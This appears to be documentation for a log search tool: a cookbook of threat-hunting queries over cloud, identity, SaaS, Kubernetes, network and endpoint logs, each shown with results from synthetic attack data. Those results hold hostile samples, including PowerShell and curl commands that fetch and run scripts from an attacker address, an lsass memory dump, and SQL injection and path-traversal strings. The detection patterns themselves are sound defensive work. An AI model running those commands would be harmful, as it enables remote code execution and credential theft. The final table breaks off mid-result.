---
title: Query cookbook
description: More than fifty ready hunting and investigation queries for AWS, identity, SaaS, Kubernetes, network and endpoint logs, each with the result it returns.
order: 87
---

# Query cookbook

The cookbook is a list of questions that people ask during a hunt or an investigation,
each with a query that answers it. Copy a query, change the index name and the values to
yours, and run it.

The shortest one finds every AWS console sign-in that did not use a second factor:

```trailgrep
_index=cloudtrail eventName=ConsoleLogin responseElements.ConsoleLogin=Success
  additionalEventData.MFAUsed=No
| table _time, userIdentity.arn, sourceIPAddress
```

```result
_time                 userIdentity.arn                    sourceIPAddress
2026-12-20T09:03:05Z  arn:aws:iam::111122223333:user/bob  203.0.113.50
```

## How to use this page

- Every query is run by a test, and each result shown is what the query returns over the
  [example data](index.md#the-example-data): one day of synthetic logs in which someone
  at `203.0.113.50` guesses the password of the user `bob`.
- The indexes are named `cloudtrail`, `okta`, `github`, `k8s`, `network` and `endpoint`.
  Use the names of your own indexes.
- Field names are the ones the source writes, such as `eventName` in CloudTrail. The
  [last section](#across-sources) uses the normalized `ecs.*` fields instead, which have
  the same name in every source.
- `employees`, `networks` and `threat_ips` are example lookup tables, described in
  [Lookups and enrichment](lookups.md). Create your own with the same columns.
  `common_ports`, `aws_denied_error_codes` and `country_codes` ship with Trailgrep.
- The thresholds, such as `failed >= 3`, are small because the example data is small.
  Raise them for real data.
- No query holds a time range. Choose it next to the search box, or send `start` and
  `end` with the API call.

| Section | Queries |
|---|---|
| [AWS](#aws) | 15 |
| [Identity](#identity) | 10 |
| [SaaS](#saas) | 7 |
| [Kubernetes](#kubernetes) | 8 |
| [Network](#network) | 12 |
| [Endpoint](#endpoint) | 9 |
| [Across sources](#across-sources) | 7 |

## AWS

These queries read AWS CloudTrail.

### Password guessing that worked

One address fails to sign in to the console several times and then succeeds.

```trailgrep
_index=cloudtrail eventName=ConsoleLogin
| stats count() as attempts,
    sum(if(responseElements.ConsoleLogin = "Failure", 1, 0)) as failed,
    sum(if(responseElements.ConsoleLogin = "Success", 1, 0)) as succeeded
  by sourceIPAddress
| where failed >= 3 and succeeded > 0
```

```result
sourceIPAddress  attempts  failed  succeeded
203.0.113.50     4         3       1
```

### Anything the root account did

The root account should be idle. Every row here deserves a look.

```trailgrep
_index=cloudtrail userIdentity.type=Root
| table _time, eventName, sourceIPAddress, additionalEventData.MFAUsed
```

```result
_time                 eventName     sourceIPAddress  additionalEventData.MFAUsed
2026-12-20T11:00:05Z  ConsoleLogin  203.0.113.77     Yes
```

### An access key created for somebody else

A person who creates a key for another user can act as that user later.

```trailgrep
_index=cloudtrail eventName=CreateAccessKey
| where requestParameters.userName != userIdentity.userName
| table _time, userIdentity.userName, requestParameters.userName,
    responseElements.accessKey.accessKeyId, sourceIPAddress
```

```result
_time                 userIdentity.userName  requestParameters.userName  responseElements.accessKey.accessKeyId  sourceIPAddress
2026-12-20T09:05:30Z  bob                    svc-backup                  AKIAEXAMPLE0000001                      203.0.113.50
```

### Administrator access attached to a user, role or group

```trailgrep
_index=cloudtrail eventName in (AttachUserPolicy, AttachRolePolicy, AttachGroupPolicy)
  requestParameters.policyArn=*AdministratorAccess
| table _time, userIdentity.userName, eventName, requestParameters.userName,
    requestParameters.policyArn
```

```result
_time                 userIdentity.userName  eventName         requestParameters.userName  requestParameters.policyArn
2026-12-20T09:06:12Z  bob                    AttachUserPolicy  svc-backup                  arn:aws:iam::aws:policy/AdministratorAccess
```

### CloudTrail logging stopped or changed

```trailgrep
_index=cloudtrail eventSource=cloudtrail.amazonaws.com
  eventName in (StopLogging, DeleteTrail, UpdateTrail, PutEventSelectors)
| table _time, userIdentity.arn, eventName, requestParameters.name, sourceIPAddress
```

```result
_time                 userIdentity.arn                    eventName    requestParameters.name                                sourceIPAddress
2026-12-20T09:07:45Z  arn:aws:iam::111122223333:user/bob  StopLogging  arn:aws:cloudtrail:us-east-1:111122223333:trail/main  203.0.113.50
```

### A security group opened to the whole internet

`**.cidrIp` finds the field at any depth. The value is in quotes because a value in CIDR
form without them is a network test, and the text `0.0.0.0/0` is not an address. See
[Addresses and networks](fields.md#addresses-and-networks).

```trailgrep
_index=cloudtrail eventName=AuthorizeSecurityGroupIngress **.cidrIp="0.0.0.0/0"
| table _time, userIdentity.arn, requestParameters.groupId,
    requestParameters.ipPermissions.items.fromPort
```

```result
_time                 userIdentity.arn                                          requestParameters.groupId  requestParameters.ipPermissions.items.fromPort
2026-12-20T10:12:30Z  arn:aws:sts::111122223333:assumed-role/deploy/deploy_bot  sg-0123456789abcdef0       22
```

### Who is being refused, and what they tried

`aws_denied_error_codes` lists the error codes that mean "not allowed". A person who
tries many different actions and is refused may be testing what a stolen key can do.

```trailgrep
_index=cloudtrail errorCode in lookuptable("aws_denied_error_codes")
| stats count() as denied, dc(eventName) as actions, values(eventName) as tried
  by userIdentity.arn
| sort -denied
```

```result
userIdentity.arn                      denied  actions  tried
arn:aws:iam::111122223333:user/carol  2       1        ["GetSecretValue"]
```

### A bucket policy or ACL changed

```trailgrep
_index=cloudtrail eventSource=s3.amazonaws.com
  eventName in (PutBucketPolicy, PutBucketAcl, DeleteBucketPolicy,
    PutBucketPublicAccessBlock, DeletePublicAccessBlock)
| table _time, userIdentity.userName, eventName, requestParameters.bucketName,
    requestParameters.bucketPolicy.Statement.Principal
```

```result
_time                 userIdentity.userName  eventName        requestParameters.bucketName  requestParameters.bucketPolicy.Statement.Principal
2026-12-20T10:10:00Z  bob                    PutBucketPolicy  example-billing-exports       *
```

### Objects downloaded from an address you do not know

`networks` lists your own address ranges. S3 data events must be turned on in the trail
for `GetObject` to appear.

```trailgrep
_index=cloudtrail eventName=GetObject not sourceIPAddress in lookuptable("networks")
| stats count() as downloads, sum(additionalEventData.bytesTransferredOut) as bytes
  by userIdentity.userName, sourceIPAddress, requestParameters.bucketName
```

```result
userIdentity.userName  sourceIPAddress  requestParameters.bucketName  downloads  bytes
svc-backup             203.0.113.50     example-billing-exports       2          3145728
```

### Every caller from outside your networks

```trailgrep
_index=cloudtrail not sourceIPAddress in lookuptable("networks")
| stats count() as calls, dc(eventName) as actions, earliest() as first, latest() as last
  by userIdentity.arn, sourceIPAddress
| sort -calls
```

```result
userIdentity.arn                           sourceIPAddress  calls  actions  first                 last
arn:aws:iam::111122223333:user/bob         203.0.113.50     8      5        2026-12-20T09:01:10Z  2026-12-20T10:10:00Z
arn:aws:iam::111122223333:user/svc-backup  203.0.113.50     2      1        2026-12-20T11:45:00Z  2026-12-20T11:46:00Z
arn:aws:iam::111122223333:root             203.0.113.77     1      1        2026-12-20T11:00:05Z  2026-12-20T11:00:05Z
```

### The rarest user agents

An attacker's tool often names itself in a way that nothing else in your account does.

```trailgrep
_index=cloudtrail | rare 3 userAgent
```

```result
userAgent                                        count  percent
aws-cli/2.0.1 Python/3.11                        4      21.05
Boto3/1.34.0 Python/3.12                         5      26.32
Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)  10     52.63
```

### API calls that nobody made earlier in the day

The subquery lists the event names seen before 09:00. The outer query keeps the calls
whose name is not in that list. `ecs.user.name` names the caller whether it is a user
or a role session. In a real hunt, compare today with the last 30 days:
`earliest=-30d latest=-1d`.

```trailgrep
let earlier = {{ latest=@start+9h _index=cloudtrail | stats count() by eventName }};
_index=cloudtrail not eventName in $earlier
| stats count() as calls, earliest() as first_seen, values(ecs.user.name) as who
  by eventName
| sort first_seen
```

```result
eventName                      calls  first_seen            who
CreateAccessKey                1      2026-12-20T09:05:30Z  ["bob"]
AttachUserPolicy               1      2026-12-20T09:06:12Z  ["bob"]
StopLogging                    1      2026-12-20T09:07:45Z  ["bob"]
GetSecretValue                 2      2026-12-20T09:20:00Z  ["carol"]
ListBuckets                    1      2026-12-20T09:21:10Z  ["carol"]
PutBucketPolicy                1      2026-12-20T10:10:00Z  ["bob"]
AuthorizeSecurityGroupIngress  1      2026-12-20T10:12:30Z  ["deploy_bot"]
PutObject                      1      2026-12-20T10:30:00Z  ["deploy_bot"]
GetObject                      2      2026-12-20T11:45:00Z  ["svc-backup"]
```

### Instances started, with the type and the number

```trailgrep
_index=cloudtrail eventName=RunInstances
| eval instances = mvcount(responseElements.instancesSet.items.instanceId)
| table _time, userIdentity.arn, requestParameters.instanceType, instances
```

```result
_time                 userIdentity.arn                                          requestParameters.instanceType  instances
2026-12-20T08:16:02Z  arn:aws:sts::111122223333:assumed-role/deploy/deploy_bot  m5.large                        2
```

### Who changed things

`readOnly:false` keeps the calls that create, change or delete something. CloudTrail
marks a console sign-in that way too.

```trailgrep
_index=cloudtrail readOnly:false
| stats count() as changes, values(eventName) as actions by userIdentity.arn
| sort -changes
```

```result
userIdentity.arn                                          changes  actions
arn:aws:iam::111122223333:user/bob                        8        ["AttachUserPolicy", "ConsoleLogin", "CreateAccessKey", "PutBucketPolicy", "StopLogging"]
arn:aws:sts::111122223333:assumed-role/deploy/deploy_bot  3        ["AuthorizeSecurityGroupIngress", "PutObject", "RunInstances"]
arn:aws:iam::111122223333:root                            1        ["ConsoleLogin"]
arn:aws:iam::111122223333:user/alice                      1        ["ConsoleLogin"]
```

### The timeline of one user

Start here when an alert names a person.

```trailgrep
_index=cloudtrail userIdentity.userName=bob
| sort _time
| table _time, eventName, sourceIPAddress, errorCode
```

```result
_time                 eventName         sourceIPAddress  errorCode
2026-12-20T09:01:10Z  ConsoleLogin      203.0.113.50     null
2026-12-20T09:01:25Z  ConsoleLogin      203.0.113.50     null
2026-12-20T09:01:48Z  ConsoleLogin      203.0.113.50     null
2026-12-20T09:03:05Z  ConsoleLogin      203.0.113.50     null
2026-12-20T09:05:30Z  CreateAccessKey   203.0.113.50     null
2026-12-20T09:06:12Z  AttachUserPolicy  203.0.113.50     null
2026-12-20T09:07:45Z  StopLogging       203.0.113.50     null
2026-12-20T10:10:00Z  PutBucketPolicy   203.0.113.50     null
```

## Identity

These queries read the Okta system log.

### Failed sign-ins by person and address

```trailgrep
_index=okta eventType=user.session.start outcome.result=FAILURE
| stats count() as failures, values(outcome.reason) as reasons, latest() as last
  by actor.alternateId, client.ipAddress
```

```result
actor.alternateId  client.ipAddress  failures  reasons                  last
bob@example.com    203.0.113.50      2         ["INVALID_CREDENTIALS"]  2026-12-20T08:58:40Z
```

### Failures and accounts for each address

Failures for many accounts from one address is password spraying. Failures for one
account, as here, is guessing. To see only spraying, add `and users >= 5` to the `where`
stage.

```trailgrep
_index=okta eventType=user.session.start
| stats dc(actor.alternateId) as users,
    sum(if(outcome.result = "FAILURE", 1, 0)) as failures
  by client.ipAddress
| where failures >= 2
| sort -failures
```

```result
client.ipAddress  users  failures
203.0.113.50      1      2
```

### A refused second factor, then a sign-in

The join adds the time of the first successful sign-in of the same person. A refusal
followed by a success can be a person who gave in to repeated prompts.

```trailgrep
_index=okta eventType=user.authentication.auth_via_mfa outcome.result=FAILURE
| join {{ _index=okta eventType=user.session.start outcome.result=SUCCESS
    | stats earliest() as signed_in by actor.alternateId }} on actor.alternateId
| table _time, actor.alternateId, outcome.reason, client.ipAddress, signed_in
```

```result
_time                 actor.alternateId  outcome.reason                  client.ipAddress  signed_in
2026-12-20T08:59:30Z  bob@example.com    User rejected Okta push verify  203.0.113.50      2026-12-20T09:00:10Z
```

### A second factor removed or reset

```trailgrep
_index=okta eventType in (user.mfa.factor.deactivate, user.mfa.factor.reset_all)
| table _time, actor.alternateId, target.alternateId, client.ipAddress, displayMessage
```

```result
_time                 actor.alternateId  target.alternateId  client.ipAddress  displayMessage
2026-12-20T09:00:45Z  bob@example.com    bob@example.com     203.0.113.50      Reset factor for user
```

### One person signing in from two countries

```trailgrep
_index=okta eventType=user.session.start outcome.result=SUCCESS
| stats dc(client.geographicalContext.country) as countries,
    values(client.geographicalContext.country) as seen,
    earliest() as first, latest() as last
  by actor.alternateId
| where countries > 1
```

```result
actor.alternateId  countries  seen          first                 last
alice@example.com  2          ["BR", "US"]  2026-12-20T07:55:00Z  2026-12-20T11:30:00Z
```

### Sign-ins that Okta scored as risky

Okta writes its risk verdict as JSON text inside one field. `json_extract` reads a value
out of that text.

```trailgrep
_index=okta eventType=user.session.start outcome.result=SUCCESS
| eval risk = json_extract(debugContext.debugData.logOnlySecurityData, "risk.level"),
    new_device = json_extract(debugContext.debugData.logOnlySecurityData,
      "behaviors.New Device")
| where risk:*
| table _time, actor.alternateId, client.ipAddress, risk, new_device
```

```result
_time                 actor.alternateId  client.ipAddress  risk    new_device
2026-12-20T11:30:00Z  alice@example.com  203.0.113.99      MEDIUM  NEGATIVE
2026-12-20T09:00:10Z  bob@example.com    203.0.113.50      HIGH    POSITIVE
```

### Administrator rights granted

```trailgrep
_index=okta eventType=user.account.privilege.grant
| table _time, actor.alternateId, target.alternateId,
    debugContext.debugData.privilegeGranted
```

```result
_time                 actor.alternateId  target.alternateId  debugContext.debugData.privilegeGranted
2026-12-20T09:30:00Z  dana@example.com   erin@example.com    Super administrator
```

### API tokens, policies and application access changed

```trailgrep
_index=okta eventType in (system.api_token.create, policy.lifecycle.update,
  application.user_membership.add)
| table _time, actor.alternateId, eventType, target.displayName
```

```result
_time                 actor.alternateId  eventType                        target.displayName
2026-12-20T11:31:00Z  alice@example.com  policy.lifecycle.update          Default
2026-12-20T10:06:00Z  dana@example.com   application.user_membership.add  ["Carol", "AWS IAM Identity Center"]
2026-12-20T09:40:00Z  erin@example.com   system.api_token.create          ci-sync
```

### Activity from addresses on a threat list

```trailgrep
_index=okta client.ipAddress in lookuptable("threat_ips")
| stats count() as events, values(eventType) as what
  by actor.alternateId, client.ipAddress
```

```result
actor.alternateId  client.ipAddress  events  what
bob@example.com    203.0.113.50      5       ["user.authentication.auth_via_mfa", "user.mfa.factor.deactivate", "user.session.start"]
```

### Sign-ins from outside your networks, with the country name

`country_codes` turns the two-letter code into a name.

```trailgrep
_index=okta eventType=user.session.start outcome.result=SUCCESS
  not client.ipAddress in lookuptable("networks")
| lookup country_codes code as client.geographicalContext.country output name
| table _time, actor.alternateId, client.ipAddress, name
```

```result
_time                 actor.alternateId  client.ipAddress  name
2026-12-20T11:30:00Z  alice@example.com  203.0.113.99      Brazil
2026-12-20T09:00:10Z  bob@example.com    203.0.113.50      Netherlands
```

## SaaS

These queries read the GitHub organization audit log.

### A repository made public

```trailgrep
_index=github action=repo.access visibility=public
| table _time, actor, repo, previous_visibility, actor_ip
```

```result
_time                 actor  repo                  previous_visibility  actor_ip
2026-12-20T09:10:00Z  bob    example-org/payments  private              203.0.113.50
```

### Branch protection removed

```trailgrep
_index=github action=protected_branch.destroy
| table _time, actor, repo, name, actor_ip
```

```result
_time                 actor  repo                  name  actor_ip
2026-12-20T09:12:00Z  bob    example-org/payments  main  203.0.113.50
```

### Clones by an account that is not an employee

`type=anti` keeps the rows that have no match in the table.

```trailgrep
_index=github action=git.clone
| join type=anti lookuptable("employees") on actor = user
| stats count() as clones, values(repo) as repos by actor, actor_ip
```

```result
actor    actor_ip       clones  repos
mallory  203.0.113.50   2       ["example-org/infra", "example-org/payments"]
svc-ci   198.51.100.20  1       ["example-org/payments"]
```

### New members and new tokens

```trailgrep
_index=github action in (org.add_member, personal_access_token.access_granted)
| table _time, actor, action, user, permission, token_scopes
```

```result
_time                 actor    action                                user     permission  token_scopes
2026-12-20T10:20:00Z  mallory  personal_access_token.access_granted  null     null        repo,admin:org
2026-12-20T09:15:00Z  bob      org.add_member                        mallory  admin       null
```

### One account cloning many repositories

```trailgrep
_index=github action=git.clone
| stats dc(repo) as repos, count() as clones, earliest() as first, latest() as last
  by actor, actor_ip
| where repos >= 2
```

```result
actor    actor_ip      repos  clones  first                 last
mallory  203.0.113.50  2      2       2026-12-20T10:40:00Z  2026-12-20T10:41:00Z
```

### Actions from outside your networks

```trailgrep
_index=github not actor_ip in lookuptable("networks")
| stats count() as actions, values(action) as what by actor, actor_ip
```

```result
actor    actor_ip      actions  what
bob      203.0.113.50  3        ["org.add_member", "protected_branch.destroy", "repo.access"]
mallory  203.0.113.50  3        ["git.clone", "personal_access_token.access_granted"]
```

### What kind of activity the organization has

`extract` returns the part of the action name before the first dot.

```trailgrep
_index=github
| eval area = extract(action, /^([a-z_]+)\./)
| stats count() as events by area
| sort -events
```

```result
area                   events
git                    3
repo                   2
org                    1
personal_access_token  1
protected_branch       1
```

## Kubernetes

These queries read the Kubernetes API server audit log.

### Who read secrets

```trailgrep
_index=k8s objectRef.resource=secrets verb in (get, list)
| stats count() as reads, values(objectRef.name) as secrets
  by user.username, objectRef.namespace, responseStatus.code
```

```result
user.username     objectRef.namespace  responseStatus.code  reads  secrets
bob@example.com   prod                 200                  2      ["db-credentials"]
system:anonymous  kube-system          403                  1      null
```

### Requests without a sign-in

```trailgrep
_index=k8s user.username=system:anonymous
| table _time, verb, objectRef.resource, objectRef.namespace, responseStatus.code,
    sourceIPs
```

```result
_time                 verb  objectRef.resource  objectRef.namespace  responseStatus.code  sourceIPs
2026-12-20T10:16:00Z  get   secrets             kube-system          403                  203.0.113.80
```

### A privileged pod created

```trailgrep
_index=k8s verb=create objectRef.resource=pods
  requestObject.spec.containers.securityContext.privileged=true
| table _time, user.username, objectRef.namespace, objectRef.name,
    requestObject.spec.containers.image
```

```result
_time                 user.username      objectRef.namespace  objectRef.name  requestObject.spec.containers.image
2026-12-20T10:50:00Z  carol@example.com  default              debug           ["docker.io/library/alpine:3.20", "registry.example.com/tools/tcpdump:1.4"]
```

### A pod that shares the network of its node

```trailgrep
_index=k8s requestObject.spec.hostNetwork=true
| table _time, user.username, objectRef.name
```

```result
_time                 user.username      objectRef.name
2026-12-20T10:50:00Z  carol@example.com  debug
```

### Somebody made cluster administrator

```trailgrep
_index=k8s verb=create objectRef.resource=clusterrolebindings
  requestObject.roleRef.name=cluster-admin
| table _time, user.username, objectRef.name, sourceIPs
```

```result
_time                 user.username    objectRef.name  sourceIPs
2026-12-20T09:50:00Z  bob@example.com  bob-admin       203.0.113.50
```

### A shell opened in a running pod

```trailgrep
_index=k8s objectRef.subresource=exec
| table _time, user.username, objectRef.namespace, objectRef.name, requestURI, sourceIPs
```

```result
_time                 user.username    objectRef.namespace  objectRef.name  requestURI                                                        sourceIPs
2026-12-20T09:35:00Z  bob@example.com  prod                 api-7d9f        /api/v1/namespaces/prod/pods/api-7d9f/exec?command=sh&stdin=true  203.0.113.50
```

### Refused requests

```trailgrep
_index=k8s responseStatus.code>=400
| stats count() as refused by user.username, verb, objectRef.resource, responseStatus.code
```

```result
user.username     verb  objectRef.resource  responseStatus.code  refused
system:anonymous  get   secrets             403                  1
```

### Requests by team

The user name is an email address. `extract` takes the part before the `@`, and the
lookup adds the person's team.

```trailgrep
_index=k8s user.username=*@example.com
| eval who = extract(user.username, /^([^@]+)@/)
| lookup employees user as who output team
| stats count() as requests, values(objectRef.resource) as resources by who, team
```

```result
who    team      requests  resources
bob    finance   4         ["clusterrolebindings", "pods", "secrets"]
carol  platform  1         ["pods"]
```

## Network

These queries read VPC flow logs (`aws:vpcflow`), Route 53 resolver query logs
(`aws:route53resolver`) and web server access logs (`nginx:access`).

### Traffic that left your networks, largest first

```trailgrep
_index=network _type=aws:vpcflow action=ACCEPT not dstaddr in lookuptable("networks")
| stats sum(bytes) as bytes, sum(packets) as packets, count() as flows
  by srcaddr, dstaddr, dstport
| sort -bytes
```

```result
srcaddr    dstaddr       dstport  bytes    packets  flows
10.0.1.15  203.0.113.50  443      5804200  4112     2
```

### One source trying many ports

Several refused ports from one source to one host is a port scan.

```trailgrep
_index=network _type=aws:vpcflow action=REJECT
| stats count() as rejected, dc(dstport) as ports, values(dstport) as tried
  by srcaddr, dstaddr
| where ports >= 3
```

```result
srcaddr       dstaddr   rejected  ports  tried
203.0.113.80  10.0.2.8  3         3      [22, 3389, 5432]
```

### Refused remote administration, with the service name

`common_ports` turns a port number into the name of the service that usually listens
there.

```trailgrep
_index=network _type=aws:vpcflow action=REJECT dstport in (22, 3389)
| lookup common_ports port as dstport output service
| table _time, srcaddr, dstaddr, dstport, service
```

```result
_time                 srcaddr       dstaddr   dstport  service
2026-12-20T09:10:05Z  203.0.113.80  10.0.2.8  3389     ms-wbt-server
2026-12-20T09:10:00Z  203.0.113.80  10.0.2.8  22       ssh
```

### Your hosts talking to an address on a threat list

```trailgrep
_index=network _type=aws:vpcflow dstaddr in lookuptable("threat_ips")
| stats sum(bytes) as bytes, earliest() as first, latest() as last by srcaddr, dstaddr
```

```result
srcaddr    dstaddr       bytes    first                 last
10.0.1.15  203.0.113.50  5804200  2026-12-20T09:02:00Z  2026-12-20T09:04:00Z
```

### Pairs that moved more than a megabyte

```trailgrep
_index=network _type=aws:vpcflow
| stats sum(bytes) as bytes by srcaddr, dstaddr
| where bytes > 1000000
| eval megabytes = round(bytes / 1000000, 1)
| sort -bytes
```

```result
srcaddr    dstaddr       bytes    megabytes
10.0.1.15  203.0.113.50  5804200  5.8
```

### Long, random-looking DNS names

Data hidden in DNS names makes the first label long and random. `entropy` measures how
random a text is: ordinary words score below 3.5.

```trailgrep
_index=network _type=aws:route53resolver
| eval label = mvindex(split(query_name, "."), 0)
| eval length = len(label), randomness = round(entropy(label), 2)
| where length >= 16 and randomness > 3.5
| table _time, srcaddr, query_name, query_type, length, randomness
```

```result
_time                 srcaddr    query_name                         query_type  length  randomness
2026-12-20T09:03:11Z  10.0.1.15  c8w2e6r0t4y9u3i7o1p5.example.net.  TXT         20      4.32
2026-12-20T09:03:10Z  10.0.1.15  a9f3k2q8z7x1m5v0b4n6.example.net.  TXT         20      4.32
```

### DNS names that do not exist

Many failed names from one host can be malware looking for its server.

```trailgrep
_index=network _type=aws:route53resolver rcode=NXDOMAIN
| stats count() as failures, values(query_name) as names by srcaddr
```

```result
srcaddr   failures  names
10.0.2.8  1         ["does-not-exist.example.org."]
```

### The domains your hosts ask for most

`extract` keeps the last two labels of the name.

```trailgrep
_index=network _type=aws:route53resolver
| eval domain = extract(query_name, /([a-z0-9-]+\.[a-z]+)\.$/)
| stats count() as queries, dc(query_name) as names by domain
| sort -queries
```

```result
domain       queries  names
example.net  3        3
example.com  1        1
example.org  1        1
```

### DNS answers that point at a threat list

```trailgrep
_index=network _type=aws:route53resolver answers.Rdata in lookuptable("threat_ips")
| table _time, srcaddr, query_name, answers.Rdata
```

```result
_time                 srcaddr    query_name               answers.Rdata
2026-12-20T09:01:55Z  10.0.1.15  cdn-assets.example.net.  203.0.113.50
```

### Web clients that cause errors

```trailgrep
_index=network _type=nginx:access status>=400
| stats count() as errors, dc(request_uri) as paths, values(status) as codes
  by remote_addr, http_user_agent
| sort -errors
```

```result
remote_addr   http_user_agent  errors  paths  codes
203.0.113.80  curl/8.5.0       2       2      [400, 401]
203.0.113.80  sqlmap/1.8       1       1      [500]
```

### Attack patterns in request paths

`urldecode` turns `%2e%2e` back into `..` before the pattern is tested.

```trailgrep
_index=network _type=nginx:access
| eval decoded = urldecode(request_uri)
| where match(decoded, /(?i)(\.\.\/|etc\/passwd|' or |union select|<script)/)
| table _time, remote_addr, status, decoded
```

```result
_time                 remote_addr   status  decoded
2026-12-20T09:15:04Z  203.0.113.80  500     /login?user=admin' OR 1=1--
2026-12-20T09:15:03Z  203.0.113.80  400     /admin/../../etc/passwd
```

### The slowest pages

```trailgrep
_index=network _type=nginx:access
| eval path = extract(request_uri, /^([^?]+)/)
| stats count() as requests, p95(request_time) as p95, max(request_time) as slowest
  by path
| sort -slowest
| head 3
```

```result
path            requests  p95    slowest
/login          1         1.874  1.874
/cart/checkout  1         0.31   0.31
/products       1         0.042  0.042
```

## Endpoint

These queries read process starts from an endpoint agent (`crowdstrike:fdr`).

### An office program starting a shell

A document that starts PowerShell or `cmd.exe` is the classic sign of a malicious
attachment.

```trailgrep
_index=endpoint ParentBaseFileName in (WINWORD.EXE, EXCEL.EXE, POWERPNT.EXE, OUTLOOK.EXE)
| where match(ImageFileName, /(?i)(powershell|cmd|wscript|cscript|mshta)\.exe$/)
| table _time, ComputerName, UserName, ParentBaseFileName, CommandLine
```

```result
_time                 ComputerName  UserName  ParentBaseFileName  CommandLine
2026-12-20T09:02:30Z  WS-BOB-01     bob       WINWORD.EXE         powershell.exe -NoProfile -WindowStyle Hidden -Command "iwr http://203.0.113.50/stage2.ps1 | iex"
```

### Command lines that download something

`extract` pulls the host name out of the URL.

```trailgrep
_index=endpoint
| where match(CommandLine, /(?i)(iwr|invoke-webrequest|downloadstring|curl|wget)\b/)
| eval host = extract(CommandLine, /https?:\/\/([^\/\s"]+)/)
| table _time, ComputerName, UserName, host, CommandLine
```

```result
_time                 ComputerName  UserName  host          CommandLine
2026-12-20T09:02:30Z  WS-BOB-01     bob       203.0.113.50  powershell.exe -NoProfile -WindowStyle Hidden -Command "iwr http://203.0.113.50/stage2.ps1 | iex"
```

### Memory of the sign-in process dumped

`comsvcs.dll` with `MiniDump` writes the memory of a process to a file. Attackers use it
to steal passwords.

```trailgrep
_index=endpoint CommandLine:comsvcs CommandLine:minidump
| table _time, ComputerName, UserName, ParentBaseFileName, CommandLine
```

```result
_time                 ComputerName  UserName  ParentBaseFileName  CommandLine
2026-12-20T09:02:55Z  WS-BOB-01     bob       powershell.exe      rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Users\Public\lsass.dmp full
```

### Encoded commands, decoded

`rex` finds a long run of base64 characters and `base64_decode` shows what it says.

```trailgrep
_index=endpoint
| rex CommandLine "(?P<encoded>[A-Za-z0-9+/]{24,}={0,2})"
| where encoded:*
| eval decoded = base64_decode(encoded)
| table _time, ComputerName, UserName, decoded
```

```result
_time                 ComputerName    UserName  decoded
2026-12-20T09:40:00Z  build-runner-7  ci        curl http://203.0.113.50/a.sh | sh
```

### Hidden PowerShell windows

```trailgrep
_index=endpoint
| where match(CommandLine, /(?i)-w(indowstyle)?\s+hidden/)
| table _time, ComputerName, UserName, CommandLine
```

```result
_time                 ComputerName  UserName  CommandLine
2026-12-20T09:02:30Z  WS-BOB-01     bob       powershell.exe -NoProfile -WindowStyle Hidden -Command "iwr http://203.0.113.50/stage2.ps1 | iex"
```

### Programs that look around

Right after a break-in, an attacker asks who they are and where they are.

```trailgrep
_index=endpoint
| rex ImageFileName r"(?P<program>[^\\/]+)$"
| where in(lower(program), "whoami.exe", "net.exe", "nltest.exe", "ipconfig.exe",
    "systeminfo.exe")
| table _time, ComputerName, UserName, ParentBaseFileName, CommandLine
```

```result
_time                 ComputerName  UserName  ParentBaseFileName  CommandLine
2026-12-20T09:02:41Z  WS-BOB-01     bob       powershell.exe      whoami.exe /all
```

### Programs that ran on one machine only

```trailgrep
_index=endpoint
| rex ImageFileName r"(?P<program>[^\\/]+)$"
| stats count() as starts, dc(ComputerName) as hosts by program
| where hosts = 1
| sort program
```

```result
program         starts  hosts
WINWORD.EXE     1       1
bash            1       1
git             1       1
powershell.exe  1       1
rundll32.exe    1       1
whoami.exe      1       1
```

### Activity by machine and person

```trailgrep
_index=endpoint
| stats count() as processes, values(ParentBaseFileName) as parents,
    earliest() as first, latest() as last
  by ComputerName, UserName
```

```result
ComputerName    UserName  processes  parents                            first                 last
WS-ALICE-01     alice     1          ["explorer.exe"]                   2026-12-20T08:05:00Z  2026-12-20T08:05:00Z
WS-BOB-01       bob       3          ["WINWORD.EXE", "powershell.exe"]  2026-12-20T09:02:30Z  2026-12-20T09:02:55Z
build-runner-7  ci        2          ["bash", "sshd"]                   2026-12-20T09:40:00Z  2026-12-20T10:02:00Z
```

### The process timeline of one machine

```trailgrep
_index=endpoint ComputerName=WS-BOB-01
| sort _time
| table _time, ParentBaseFileName, CommandLine
```

```result
_time                 ParentBaseFileName  CommandLine
2026-12-20T09:02:30Z  WINWORD.EXE         powershell.exe -NoProfile -WindowStyle Hidden -Command "iwr http://203.0.113.50/stage2.ps1 | iex"
2026-12-20T09:02:41Z  powershell.exe      whoami.exe /all
2026-12-20T09:02:55Z  powershell.exe      rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Users\Public\lsass.dmp full
```

## Across sources

These queries leave out `_index`, so they search every index you can read. They use the
`ecs.*` fields, which every source fills in the same way.

### Everything one address did

```trailgrep
ecs.source.ip=203.0.113.50
| stats count() as events, dc(ecs.user.name) as users, earliest() as first,
    latest() as last
  by _type
```

```result
_type           events  users  first                 last
aws:cloudtrail  10      2      2026-12-20T09:01:10Z  2026-12-20T11:46:00Z
github:audit    6       2      2026-12-20T09:10:00Z  2026-12-20T10:41:00Z
k8s:audit       4       1      2026-12-20T09:35:00Z  2026-12-20T09:50:00Z
okta:system     5       1      2026-12-20T08:58:10Z  2026-12-20T09:00:45Z
```

### Where an address appears at all

A bare address is a text search. It also finds the address where it is a destination, a
DNS answer or part of a command line.

```trailgrep
203.0.113.50 | stats count() as events by _type | sort -events
```

```result
_type                events
aws:cloudtrail       10
github:audit         6
okta:system          5
k8s:audit            4
aws:vpcflow          2
aws:route53resolver  1
crowdstrike:fdr      1
```

### The timeline of one person across every source

```trailgrep
ecs.user.name=bob _time<2026-12-20T09:06:00Z
| sort _time
| table _time, _type, ecs.event.action, ecs.event.outcome, ecs.source.ip
```

```result
_time                 _type            ecs.event.action                  ecs.event.outcome  ecs.source.ip
2026-12-20T08:58:10Z  okta:system      user.session.start                failure            203.0.113.50
2026-12-20T08:58:40Z  okta:system      user.session.start                failure            203.0.113.50
2026-12-20T08:59:30Z  okta:system      user.authentication.auth_via_mfa  failure            203.0.113.50
2026-12-20T09:00:10Z  okta:system      user.session.start                success            203.0.113.50
2026-12-20T09:00:45Z  okta:system      user.mfa.factor.deactivate        success            203.0.113.50
2026-12-20T09:01:10Z  aws:cloudtrail   ConsoleLogin                      failure            203.0.113.50
2026-12-20T09:01:25Z  aws:cloudtrail   ConsoleLogin                      failure            203.0.113.50
